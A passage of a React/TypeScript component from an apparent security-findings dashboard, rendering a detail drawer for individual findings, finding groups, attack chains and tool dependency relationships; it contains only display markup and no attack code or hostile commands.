                                                        </div>
                                                    )}
                                                    {rightDrawerContent.data.rawFinding.path && (
                                                        <div>
                                                            <span className="font-semibold text-slate-700 dark:text-slate-300">File Path:</span>
                                                            <p className="text-slate-600 dark:text-slate-400 font-mono">{rightDrawerContent.data.rawFinding.path}</p>
                                                        </div>
                                                    )}
                                                </div>
                                            </div>
                                        </div>
                                    )}

                                    {/* Solution */}
                                    {rightDrawerContent.data.solution && (
                                        <div className="space-y-4">
                                            <div className="flex items-center justify-between">
                                                <h4 className="text-lg font-semibold text-slate-900 dark:text-white">Solution</h4>
                                                <Button size="sm" variant="outline" className="text-xs bg-green-50 dark:bg-green-900/20 border-green-200 dark:border-green-700 text-green-600 dark:text-green-400">
                                                    <Zap className="h-3 w-3 mr-1" />
                                                    Generate AI Solution
                                                </Button>
                                            </div>
                                            <div className="p-4 bg-green-50 dark:bg-green-900/20 border border-green-200 dark:border-green-700 rounded-lg">
                                                <div className="prose prose-sm max-w-none text-green-800 dark:text-green-200"
                                                    dangerouslySetInnerHTML={{ __html: rightDrawerContent.data.solution }} />
                                            </div>
                                        </div>
                                    )}

                                    {/* References */}
                                    {rightDrawerContent.data.references && rightDrawerContent.data.references.length > 0 && (
                                        <div className="space-y-4">
                                            <h4 className="text-lg font-semibold text-slate-900 dark:text-white">References</h4>
                                            <div className="space-y-2">
                                                {rightDrawerContent.data.references.map((ref: string, index: number) => (
                                                    <div key={index} className="p-3 bg-blue-50 dark:bg-blue-900/20 border border-blue-200 dark:border-blue-700 rounded-lg">
                                                        <div className="prose prose-sm max-w-none text-blue-800 dark:text-blue-200"
                                                            dangerouslySetInnerHTML={{ __html: ref }} />
                                                    </div>
                                                ))}
                                            </div>
                                        </div>
                                    )}
                                </div>
                            )}

                            {rightDrawerContent.type === 'group' && (
                                <div className="space-y-6">
                                    {/* Group Header */}
                                    <div className="border-b border-slate-200 dark:border-slate-700 pb-6">
                                        <div className="flex items-start space-x-4 mb-4">
                                            <div className="w-12 h-12 bg-purple-100 dark:bg-purple-900/30 rounded-lg flex items-center justify-center">
                                                <Users className="h-6 w-6 text-purple-600 dark:text-purple-400" />
                                            </div>
                                            <div className="flex-1">
                                                <h3 className="text-2xl font-bold text-slate-900 dark:text-white mb-2">
                                                    {rightDrawerContent.data.group_title}
                                                </h3>
                                                <div className="flex items-center space-x-3 mb-3">
                                                    <div className={`px-3 py-1 rounded-full border ${getSeverityColor(rightDrawerContent.data.overall_severity)}`}>
                                                        <span className="text-sm font-semibold">{rightDrawerContent.data.overall_severity}</span>
                                                    </div>
                                                    <span className="text-sm text-slate-500 dark:text-slate-400">{rightDrawerContent.data.total_findings} findings</span>
                                                    <span className="px-2 py-1 bg-purple-100 dark:bg-purple-900/30 text-purple-600 dark:text-purple-400 text-xs rounded">
                                                        {rightDrawerContent.data.remediation_priority} Priority
                                                    </span>
                                                </div>

                                                {/* Quick Action Buttons */}
                                                <div className="flex items-center space-x-2 mb-4">
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Eye className="h-3 w-3 mr-1" />
                                                        View Findings
                                                    </Button>
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Link className="h-3 w-3 mr-1" />
                                                        Check Related
                                                    </Button>
                                                    <Button size="sm" variant="outline" className="text-xs bg-green-50 dark:bg-green-900/20 border-green-200 dark:border-green-700 text-green-600 dark:text-green-400">
                                                        <Zap className="h-3 w-3 mr-1" />
                                                        AI Solution
                                                    </Button>
                                                </div>
                                            </div>
                                        </div>
                                        <p className="text-slate-600 dark:text-slate-400 leading-relaxed">
                                            {rightDrawerContent.data.group_description}
                                        </p>
                                    </div>

                                    {/* Group Stats */}
                                    <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
                                        <div className="p-4 bg-blue-50 dark:bg-blue-900/20 border border-blue-200 dark:border-blue-700 rounded-lg">
                                            <div className="flex items-center space-x-2 mb-2">
                                                <Target className="h-5 w-5 text-blue-500" />
                                                <span className="font-semibold text-blue-800 dark:text-blue-200">Total Findings</span>
                                            </div>
                                            <p className="text-2xl font-bold text-blue-900 dark:text-blue-100">{rightDrawerContent.data.total_findings}</p>
                                        </div>
                                        <div className="p-4 bg-orange-50 dark:bg-orange-900/20 border border-orange-200 dark:border-orange-700 rounded-lg">
                                            <div className="flex items-center space-x-2 mb-2">
                                                <AlertCircle className="h-5 w-5 text-orange-500" />
                                                <span className="font-semibold text-orange-800 dark:text-orange-200">Priority</span>
                                            </div>
                                            <p className="text-lg font-bold text-orange-900 dark:text-orange-100">{rightDrawerContent.data.remediation_priority}</p>
                                        </div>
                                        <div className="p-4 bg-green-50 dark:bg-green-900/20 border border-green-200 dark:border-green-700 rounded-lg">
                                            <div className="flex items-center space-x-2 mb-2">
                                                <Clock className="h-5 w-5 text-green-500" />
                                                <span className="font-semibold text-green-800 dark:text-green-200">Estimated Time</span>
                                            </div>
                                            <p className="text-lg font-bold text-green-900 dark:text-green-100">{rightDrawerContent.data.estimated_fixing_time}</p>
                                        </div>
                                    </div>

                                    {/* Group Detail Tabs */}
                                    <div className="space-y-4">
                                        <div className="flex space-x-1 bg-slate-100 dark:bg-slate-800 rounded-lg p-1">
                                            {[
                                                { id: 'patterns', label: 'Patterns', icon: Target },
                                                { id: 'right', label: 'What Went Right', icon: TrendingUp },
                                                { id: 'wrong', label: 'What Went Wrong', icon: AlertTriangle }
                                            ].map((tab) => {
                                                const Icon = tab.icon
                                                return (
                                                    <button
                                                        key={tab.id}
                                                        onClick={() => setGroupDetailTab(tab.id as any)}
                                                        className={`flex items-center space-x-2 px-3 py-2 rounded-md text-xs font-medium transition-colors ${groupDetailTab === tab.id
                                                            ? 'bg-white dark:bg-slate-700 text-slate-900 dark:text-white shadow-sm'
                                                            : 'text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-white'
                                                            }`}
                                                    >
                                                        <Icon className="h-3 w-3" />
                                                        <span>{tab.label}</span>
                                                    </button>
                                                )
                                            })}
                                        </div>

                                        {/* Tab Content */}
                                        {groupDetailTab === 'patterns' && (
                                            <div className="space-y-4">
                                                <h4 className="text-lg font-semibold text-slate-900 dark:text-white">Common Patterns</h4>
                                                {rightDrawerContent.data.common_patterns && rightDrawerContent.data.common_patterns.length > 0 ? (
                                                    <div className="space-y-2">
                                                        {rightDrawerContent.data.common_patterns.map((pattern: string, index: number) => (
                                                            <div key={index} className="flex items-start space-x-3 p-3 bg-purple-50 dark:bg-purple-900/20 border border-purple-200 dark:border-purple-700 rounded-lg">
                                                                <div className="w-6 h-6 bg-purple-100 dark:bg-purple-900/30 rounded-full flex items-center justify-center flex-shrink-0">
                                                                    <span className="text-xs font-bold text-purple-600 dark:text-purple-400">{index + 1}</span>
                                                                </div>
                                                                <span className="text-sm text-purple-800 dark:text-purple-200 leading-relaxed">{pattern}</span>
                                                            </div>
                                                        ))}
                                                    </div>
                                                ) : (
                                                    <div className="p-4 bg-slate-50 dark:bg-slate-800 rounded-lg text-center">
                                                        <span className="text-slate-500 dark:text-slate-400">No common patterns identified</span>
                                                    </div>
                                                )}
                                            </div>
                                        )}

                                        {groupDetailTab === 'right' && (
                                            <div className="space-y-4">
                                                <h4 className="text-lg font-semibold text-slate-900 dark:text-white">What Went Right</h4>
                                                {rightDrawerContent.data.what_went_right && rightDrawerContent.data.what_went_right.length > 0 ? (
                                                    <div className="space-y-2">
                                                        {rightDrawerContent.data.what_went_right.map((item: string, index: number) => (
                                                            <div key={index} className="flex items-start space-x-3 p-3 bg-green-50 dark:bg-green-900/20 border border-green-200 dark:border-green-700 rounded-lg">
                                                                <div className="w-6 h-6 bg-green-100 dark:bg-green-900/30 rounded-full flex items-center justify-center flex-shrink-0">
                                                                    <TrendingUp className="h-3 w-3 text-green-600 dark:text-green-400" />
                                                                </div>
                                                                <span className="text-sm text-green-800 dark:text-green-200 leading-relaxed">{item}</span>
                                                            </div>
                                                        ))}
                                                    </div>
                                                ) : (
                                                    <div className="p-4 bg-slate-50 dark:bg-slate-800 rounded-lg text-center">
                                                        <span className="text-slate-500 dark:text-slate-400">No positive aspects identified</span>
                                                    </div>
                                                )}
                                            </div>
                                        )}

                                        {groupDetailTab === 'wrong' && (
                                            <div className="space-y-4">
                                                <h4 className="text-lg font-semibold text-slate-900 dark:text-white">What Went Wrong</h4>
                                                {rightDrawerContent.data.what_went_wrong && rightDrawerContent.data.what_went_wrong.length > 0 ? (
                                                    <div className="space-y-2">
                                                        {rightDrawerContent.data.what_went_wrong.map((item: string, index: number) => (
                                                            <div key={index} className="flex items-start space-x-3 p-3 bg-red-50 dark:bg-red-900/20 border border-red-200 dark:border-red-700 rounded-lg">
                                                                <div className="w-6 h-6 bg-red-100 dark:bg-red-900/30 rounded-full flex items-center justify-center flex-shrink-0">
                                                                    <AlertTriangle className="h-3 w-3 text-red-600 dark:text-red-400" />
                                                                </div>
                                                                <span className="text-sm text-red-800 dark:text-red-200 leading-relaxed">{item}</span>
                                                            </div>
                                                        ))}
                                                    </div>
                                                ) : (
                                                    <div className="p-4 bg-slate-50 dark:bg-slate-800 rounded-lg text-center">
                                                        <span className="text-slate-500 dark:text-slate-400">No issues identified</span>
                                                    </div>
                                                )}
                                            </div>
                                        )}
                                    </div>

                                    {/* Severity Distribution */}
                                    <div className="space-y-4">
                                        <h4 className="text-lg font-semibold text-slate-900 dark:text-white">Severity Distribution</h4>
                                        <div className="grid grid-cols-2 md:grid-cols-4 gap-3">
                                            {Object.entries(rightDrawerContent.data.severity_distribution).map(([severity, count]) => (
                                                <div key={severity} className={`p-4 rounded-lg border ${getSeverityColor(severity)}`}>
                                                    <div className="text-center">
                                                        <p className="text-3xl font-bold">{count as number}</p>
                                                        <p className="text-sm font-semibold">{severity}</p>
                                                        <p className="text-xs opacity-75">
                                                            {((count as number / rightDrawerContent.data.total_findings) * 100).toFixed(1)}%
                                                        </p>
                                                    </div>
                                                </div>
                                            ))}
                                        </div>
                                    </div>

                                    {/* Scanner Distribution */}
                                    <div className="space-y-4">
                                        <h4 className="text-lg font-semibold text-slate-900 dark:text-white">Scanner Distribution</h4>
                                        {rightDrawerContent.data.scanner_distribution && Object.keys(rightDrawerContent.data.scanner_distribution).length > 0 ? (
                                            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
                                                {Object.entries(rightDrawerContent.data.scanner_distribution).map(([scanner, count]) => (
                                                    <div key={scanner} className="p-4 bg-blue-50 dark:bg-blue-900/20 border border-blue-200 dark:border-blue-700 rounded-lg">
                                                        <div className="flex items-center space-x-3">
                                                            <div className="w-8 h-8 bg-blue-100 dark:bg-blue-900/30 rounded-lg flex items-center justify-center">
                                                                {getScannerIcon(scanner)}
                                                            </div>
                                                            <div className="flex-1">
                                                                <p className="text-lg font-bold text-blue-900 dark:text-blue-100">{scanner}</p>
                                                                <p className="text-sm text-blue-600 dark:text-blue-400">{count as number} findings</p>
                                                            </div>
                                                        </div>
                                                    </div>
                                                ))}
                                            </div>
                                        ) : (
                                            <div className="p-4 bg-slate-50 dark:bg-slate-800 rounded-lg text-center">
                                                <span className="text-slate-500 dark:text-slate-400">No scanner distribution data available</span>
                                            </div>
                                        )}
                                    </div>
                                </div>
                            )}

                            {rightDrawerContent.type === 'chain' && (
                                <div className="space-y-6">
                                    {/* Attack Chain Header */}
                                    <div className="border-b border-slate-200 dark:border-slate-700 pb-6">
                                        <div className="flex items-start space-x-4 mb-4">
                                            <div className="w-12 h-12 bg-red-100 dark:bg-red-900/30 rounded-lg flex items-center justify-center">
                                                <Target className="h-6 w-6 text-red-600 dark:text-red-400" />
                                            </div>
                                            <div className="flex-1">
                                                <h3 className="text-2xl font-bold text-slate-900 dark:text-white mb-2">
                                                    {rightDrawerContent.data.chain_title}
                                                </h3>
                                                <div className="flex items-center space-x-3 mb-3">
                                                    <div className={`px-3 py-1 rounded-full border ${getSeverityColor(rightDrawerContent.data.remediation_priority)}`}>
                                                        <span className="text-sm font-semibold">{rightDrawerContent.data.remediation_priority}</span>
                                                    </div>
                                                    <span className="text-sm text-slate-500 dark:text-slate-400">{rightDrawerContent.data.finding_ids?.length || 0} findings</span>
                                                    <span className="px-2 py-1 bg-red-100 dark:bg-red-900/30 text-red-600 dark:text-red-400 text-xs rounded">
                                                        Attack Chain
                                                    </span>
                                                </div>

                                                {/* Quick Action Buttons */}
                                                <div className="flex items-center space-x-2 mb-4">
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Eye className="h-3 w-3 mr-1" />
                                                        View Findings
                                                    </Button>
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Link className="h-3 w-3 mr-1" />
                                                        Check Related
                                                    </Button>
                                                    <Button size="sm" variant="outline" className="text-xs bg-green-50 dark:bg-green-900/20 border-green-200 dark:border-green-700 text-green-600 dark:text-green-400">
                                                        <Zap className="h-3 w-3 mr-1" />
                                                        AI Solution
                                                    </Button>
                                                </div>
                                            </div>
                                        </div>
                                        <p className="text-slate-600 dark:text-slate-400 leading-relaxed">
                                            {rightDrawerContent.data.chain_description}
                                        </p>
                                    </div>

                                    {/* Chain Stats */}
                                    <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
                                        <div className="p-4 bg-red-50 dark:bg-red-900/20 border border-red-200 dark:border-red-700 rounded-lg">
                                            <div className="flex items-center space-x-2 mb-2">
                                                <Target className="h-5 w-5 text-red-500" />
                                                <span className="font-semibold text-red-800 dark:text-red-200">Impact</span>
                                            </div>
                                            <p className="text-sm font-bold text-red-900 dark:text-red-100">{rightDrawerContent.data.potential_impact}</p>
                                        </div>
                                        <div className="p-4 bg-orange-50 dark:bg-orange-900/20 border border-orange-200 dark:border-orange-700 rounded-lg">
                                            <div className="flex items-center space-x-2 mb-2">
                                                <AlertCircle className="h-5 w-5 text-orange-500" />
                                                <span className="font-semibold text-orange-800 dark:text-orange-200">Complexity</span>
                                            </div>
                                            <p className="text-lg font-bold text-orange-900 dark:text-orange-100">{rightDrawerContent.data.complexity_score}</p>
                                        </div>
                                        <div className="p-4 bg-blue-50 dark:bg-blue-900/20 border border-blue-200 dark:border-blue-700 rounded-lg">
                                            <div className="flex items-center space-x-2 mb-2">
                                                <Clock className="h-5 w-5 text-blue-500" />
                                                <span className="font-semibold text-blue-800 dark:text-blue-200">Findings</span>
                                            </div>
                                            <p className="text-lg font-bold text-blue-900 dark:text-blue-100">{rightDrawerContent.data.finding_ids?.length || 0}</p>
                                        </div>
                                    </div>

                                    {/* Attack Scenarios */}
                                    {rightDrawerContent.data.attack_scenarios && rightDrawerContent.data.attack_scenarios.length > 0 && (
                                        <div className="space-y-4">
                                            <h4 className="text-lg font-semibold text-slate-900 dark:text-white">Attack Scenarios</h4>
                                            <div className="space-y-3">
                                                {rightDrawerContent.data.attack_scenarios.map((scenario: string, index: number) => (
                                                    <div key={index} className="p-4 bg-red-50 dark:bg-red-900/20 border border-red-200 dark:border-red-700 rounded-lg">
                                                        <div className="flex items-start space-x-3">
                                                            <div className="w-6 h-6 bg-red-100 dark:bg-red-900/30 rounded-full flex items-center justify-center flex-shrink-0">
                                                                <span className="text-xs font-bold text-red-600 dark:text-red-400">{index + 1}</span>
                                                            </div>
                                                            <p className="text-sm text-red-800 dark:text-red-200 leading-relaxed">{scenario}</p>
                                                        </div>
                                                    </div>
                                                ))}
                                            </div>
                                        </div>
                                    )}
                                </div>
                            )}

                            {rightDrawerContent.type === 'relationship' && (
                                <div className="space-y-6">
                                    {/* Relationship Header */}
                                    <div className="border-b border-slate-200 dark:border-slate-700 pb-6">
                                        <div className="flex items-start space-x-4 mb-4">
                                            <div className="w-12 h-12 bg-indigo-100 dark:bg-indigo-900/30 rounded-lg flex items-center justify-center">
                                                <Link className="h-6 w-6 text-indigo-600 dark:text-indigo-400" />
                                            </div>
                                            <div className="flex-1">
                                                <h3 className="text-2xl font-bold text-slate-900 dark:text-white mb-2">
                                                    Dependency Relationship
                                                </h3>
                                                <div className="flex items-center space-x-3 mb-3">
                                                    <div className={`px-3 py-1 rounded-full border ${getSeverityColor(rightDrawerContent.data.strength > 0.7 ? 'HIGH' : rightDrawerContent.data.strength > 0.4 ? 'MEDIUM' : 'LOW')}`}>
                                                        <span className="text-sm font-semibold">{rightDrawerContent.data.strength > 0.7 ? 'HIGH' : rightDrawerContent.data.strength > 0.4 ? 'MEDIUM' : 'LOW'}</span>
                                                    </div>
                                                    <span className="text-sm text-slate-500 dark:text-slate-400">Strength: {(rightDrawerContent.data.strength * 100).toFixed(0)}%</span>
                                                    <span className="px-2 py-1 bg-indigo-100 dark:bg-indigo-900/30 text-indigo-600 dark:text-indigo-400 text-xs rounded">
                                                        {rightDrawerContent.data.relationship_type}
                                                    </span>
                                                </div>

                                                {/* Quick Action Buttons */}
                                                <div className="flex items-center space-x-2 mb-4">
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Eye className="h-3 w-3 mr-1" />
                                                        View Source
                                                    </Button>
                                                    <Button size="sm" variant="outline" className="text-xs">
                                                        <Eye className="h-3 w-3 mr-1" />
                                                        View Target
                                                    </Button>
                                                    <Button size="sm" variant="outline" className="text-xs bg-green-50 dark:bg-green-900/20 border-green-200 dark:border-green-700 text-green-600 dark:text-green-400">
                                                        <Zap className="h-3 w-3 mr-1" />
                                                        AI Analysis
                                                    </Button>
                                                </div>
                                            </div>
                                        </div>
                                        <p className="text-slate-600 dark:text-slate-400 leading-relaxed">
                                            {rightDrawerContent.data.description}
                                        </p>
                                    </div>

                                    {/* Relationship Details */}
                                    <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                                        <div className="p-4 bg-blue-50 dark:bg-blue-900/20 border border-blue-200 dark:border-blue-700 rounded-lg">
                                            <div className="flex items-center space-x-2 mb-2">
                                                <Zap className="h-5 w-5 text-blue-500" />
                                                <span className="font-semibold text-blue-800 dark:text-blue-200">Source Tool</span>
                                            </div>
                                            <p className="text-sm font-bold text-blue-900 dark:text-blue-100">{rightDrawerContent.data.source_tool}</p>
                                        </div>
                                        <div className="p-4 bg-green-50 dark:bg-green-900/20 border border-green-200 dark:border-green-700 rounded-lg">
                                            <div className="flex items-center space-x-2 mb-2">
                                                <Target className="h-5 w-5 text-green-500" />
                                                <span className="font-semibold text-green-800 dark:text-green-200">Target Tool</span>
                                            </div>
                                            <p className="text-sm font-bold text-green-900 dark:text-green-100">{rightDrawerContent.data.target_tool}</p>
                                        </div>
                                    </div>

                                    {/* Evidence */}
                                    {rightDrawerContent.data.evidence && rightDrawerContent.data.evidence.length > 0 && (
                                        <div className="space-y-4">
                                            <h4 className="text-lg font-semibold text-slate-900 dark:text-white">Evidence</h4>
                                            <div className="space-y-2">
                                                {rightDrawerContent.data.evidence.map((evidence: string, index: number) => (
                                                    <div key={index} className="flex items-start space-x-2 p-3 bg-indigo-50 dark:bg-indigo-900/20 rounded-lg">
                                                        <div className="w-2 h-2 bg-indigo-500 rounded-full mt-2 flex-shrink-0"></div>
                                                        <span className="text-sm text-indigo-800 dark:text-indigo-200">{evidence}</span>
                                                    </div>
                                                ))}
                                            </div>
                                        </div>
                                    )}
                                </div>
                            )}
                        </div>
                    </div>
                </div>
            )}
        </CybersecurityLayout>
    )
}